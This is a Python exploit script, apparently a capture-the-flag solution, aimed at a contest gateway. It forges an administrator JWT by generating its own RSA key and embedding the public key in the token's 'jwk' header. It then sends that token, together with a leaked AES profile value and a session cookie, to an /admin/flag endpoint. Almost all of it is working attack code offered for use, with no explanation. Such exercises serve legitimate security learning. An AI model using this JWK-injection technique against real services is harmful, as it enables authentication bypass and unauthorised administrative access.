import jwt
import requests
import json
import base64
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

# --- CONFIG ---
GATEWAY = "http://gateway.sanchoi.iahn.hanoi.vn:30038"
COOKIES = {
    'FCTF_Auth_Token': 'eyJleHAiOjE3NzU4Nzc2MzksInJvdXRlIjoidGVhbS0xMC05LXdoYXRhYm9yaW5ndGhpbmctMTc3NTg3NTgzMCJ9.6iAB7aefAS-0Vj9Lf5O5GJBMMQmyVaLYv6bIlq4SlxI'
}

# April 2026
SERVER_NOW = 1775877600 

# 1. Generate RSA Key Pair
private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
public_key = private_key.public_key()
numbers = public_key.public_numbers()
n = base64.urlsafe_b64encode(numbers.n.to_bytes((numbers.n.bit_length() + 7) // 8, 'big')).decode().rstrip('=')
e = base64.urlsafe_b64encode(numbers.e.to_bytes((numbers.e.bit_length() + 7) // 8, 'big')).decode().rstrip('=')

jwk = {"kty": "RSA", "use": "sig", "n": n, "e": e, "alg": "RS256"}

# 2. Forge Admin JWT (matching exact iat/exp from current server window)
payload = {
    "sub": "admin",
    "role": "admin",
    "iat": SERVER_NOW - 60,
    "exp": SERVER_NOW + 3600
}
headers = {"jwk": jwk}

private_pem = private_key.private_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PrivateFormat.TraditionalOpenSSL,
    encryption_algorithm=serialization.NoEncryption()
)

forged_jwt = jwt.encode(payload, private_pem, algorithm='RS256', headers=headers)
print(f"[*] Forged JWT: {forged_jwt}")

# 3. GET /admin/flag with Forged Admin JWT and Leaked AES Profile
print("[*] Accessing /admin/flag with Forged Admin JWT and Leaked AES Profile...")
r_flag = requests.get(
    f"{GATEWAY}/admin/flag",
    headers={
        "Authorization": f"Bearer {forged_jwt}",
        "X-AES-Profile": "854611d7848b534608c02c08722cfa02ade51aa63e414c257d00f727f27fb995"
    },
    cookies=COOKIES
)
print(f"[*] Flag Status: {r_flag.status_code}")
print(f"[!!!!] FLAG: {r_flag.text}")
